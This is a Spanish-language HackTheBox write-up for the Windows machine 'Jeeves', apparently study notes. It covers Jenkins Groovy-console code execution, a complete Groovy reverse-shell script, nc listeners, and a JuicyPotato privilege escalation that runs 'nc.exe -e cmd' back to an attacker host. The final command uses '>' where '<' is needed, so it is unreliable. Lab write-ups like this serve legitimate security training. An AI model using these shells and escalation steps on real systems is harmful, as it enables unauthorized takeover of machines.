---
description: >-
  Jeeves HackTheBox Medium Windows machine writeup covering Jenkins Exploitation
  (Groovy Script Console), Breaking KeePass, Pass-the-Hash (Psexec),
  RottenPotato (SeImpersonatePrivilege), with practical
hidden: true
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - medium
  - jeeves
  - jenkins-exploitation-groovy-script-console
  - breaking-keepass
  - pass-the-hash-psexec
  - rottenpotato-seimpersonateprivilege
  - alternate-data-streams-ads
  - penetration-testing
  - privilege-escalation
---

# Jeeves HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/114" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance

creation espacd de travail

<figure><img src="../../../.gitbook/assets/image (1526).png" alt=""><figcaption></figcaption></figure>

vemos que es una maquina windows por el ttl 128&#x20;

<figure><img src="../../../.gitbook/assets/image (1527).png" alt=""><figcaption></figcaption></figure>

vamos a hacerel scan con nmap

```bash
sudo nmap -p- --open -sS -n -Pn --min-rate 5000 -vvvv 10.129.228.112 -oG allPorts
```

vemos los puertos 80,135,445,50000

<figure><img src="../../../.gitbook/assets/image (1528).png" alt=""><figcaption></figcaption></figure>

escaneo de version&#x20;

```bash
nmap -sCV -p80,135,445,50000 10.129.228.112 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1529).png" alt=""><figcaption></figcaption></figure>

en el puerto 50 000 vemos que hay esto&#x20;

Powered by Jetty:// 9.4.z-SNAPSHOT

<figure><img src="../../../.gitbook/assets/image (1530).png" alt=""><figcaption></figcaption></figure>

si hacemos brute force

```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.228.112:50000 -t 100
```

<figure><img src="../../../.gitbook/assets/image (1531).png" alt=""><figcaption></figcaption></figure>

encontramos la ruta askjeeves y dentro hay un cms jenkins d version 2.87

<figure><img src="../../../.gitbook/assets/image (1536).png" alt=""><figcaption></figcaption></figure>

vamos a hacer RCE&#x20;

vamos a dirijirnos a /scripts en la parte de consolw&#x20;

<figure><img src="../../../.gitbook/assets/image (1542).png" alt=""><figcaption></figcaption></figure>

vamos a poner li siguientes

```powershell
def process = "PowerShell.exe cmd.exe /c dir".execute()
println "Found text ${process.text}"
```

y vemos que podemos executar comandos&#x20;

<figure><img src="../../../.gitbook/assets/image (1550).png" alt=""><figcaption></figcaption></figure>

vamos a establecer un revershell&#x20;

nos pondemos en escucha puerto 443

```bash
sudo rlwrap nc -nvlp 443
```

y creamos este script

{% code overflow="wrap" %}
```powershell
Thread.start {
String host="10.10.15.2";
int port=443;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
}
```
{% endcode %}

nos llega&#x20;

<figure><img src="../../../.gitbook/assets/image (1572).png" alt=""><figcaption></figcaption></figure>

tenemos un contraseña hasheada n jenkins users admin config xml con la api tokens&#x20;

{% code overflow="wrap" %}
```bash
AQAAABAAAAAwID3cR3pyZaEkaDPU25Z0S+nrU8+gDgB0JEWORJ5L1P2T+zXc/tSs2IVn1ugWLaui54D6yYki4vhXQtGhqUSeFw==
```
{% endcode %}

y la conraseña hasheada con jb crypt

{% code overflow="wrap" %}
```bash
$2a$10$QyIjgAFa7r3x8IMyqkeCluCB7ddvbR7wUn1GmFJNO2jQp2k8roehO
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1575).png" alt=""><figcaption></figcaption></figure>

vemos la flag de user.txt

{% code overflow="wrap" %}
```bash
type C:\Users\kohsuke\Desktop\user.txt
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1576).png" alt=""><figcaption></figcaption></figure>





{% code overflow="wrap" %}
```bash
copy \\10.10.15.2\share\nc.exe C:\Users\kohsuke\Downloads\nc.exe
```
{% endcode %}

```bash
copy \\10.10.15.2\share\JuicyPotato.exe C:\Users\kohsuke\Downloads\JuicyPotato.exe
```

{% code overflow="wrap" %}
```bash
smbserver.py share $(pwd) -smb2support
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1598).png" alt=""><figcaption></figcaption></figure>

y nos ponemos en escucha&#x20;

{% code overflow="wrap" %}
```bash
rlwrap nc -nlvp 4444
```
{% endcode %}

y executamos&#x20;

{% code overflow="wrap" %}
```bash
.\JuicyPotato.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c c:/Users/kohsuke/Downloads/nc.exe -e cmd 10.10.15.2 4444"
```
{% endcode %}

somos root

<figure><img src="../../../.gitbook/assets/image (1599).png" alt=""><figcaption></figcaption></figure>

vemos en el direcotrio root

{% code overflow="wrap" %}
```
dir /r
```
{% endcode %}

que hay un archviio hm.txt:root.txt:$DATA con el flag&#x20;

para abrirlo harmeos asi&#x20;

{% code overflow="wrap" %}
```bash
more > hm.txt:root.txt:$DATA
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1606).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1607).png" alt="" width="563"><figcaption></figcaption></figure>
